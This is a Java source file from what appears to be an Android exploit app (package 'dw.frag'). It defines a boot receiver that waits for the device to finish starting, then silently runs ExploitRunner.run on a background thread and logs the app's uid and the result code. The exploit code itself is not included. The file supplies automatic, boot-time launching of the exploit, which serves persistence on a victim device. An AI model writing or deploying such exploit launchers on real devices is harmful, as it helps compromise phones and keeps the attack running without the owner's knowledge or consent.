// SPDX-License-Identifier: GPL-3.0-or-later
package dw.frag;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.util.Log;

public class BootReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent == null ? null : intent.getAction();
        Log.i(ExploitRunner.TAG, "BootReceiver action=" + action);
        if (!Intent.ACTION_BOOT_COMPLETED.equals(action)) return;

        final Context app = context.getApplicationContext();
        final PendingResult pending = goAsync();
        new Thread(() -> {
            int rc = -1;
            try {
                ExploitRunner.rep(app, "BOOT trigger uid=" + android.os.Process.myUid());
                rc = ExploitRunner.run(app);
            } catch (Throwable t) {
                ExploitRunner.rep(app, "BOOT EXCEPTION " + Log.getStackTraceString(t));
            }
            ExploitRunner.rep(app, "BOOT DONE rc=" + rc);
            try { pending.finish(); } catch (Throwable ignored) {}
        }, "dwfrag-boot").start();
    }
}
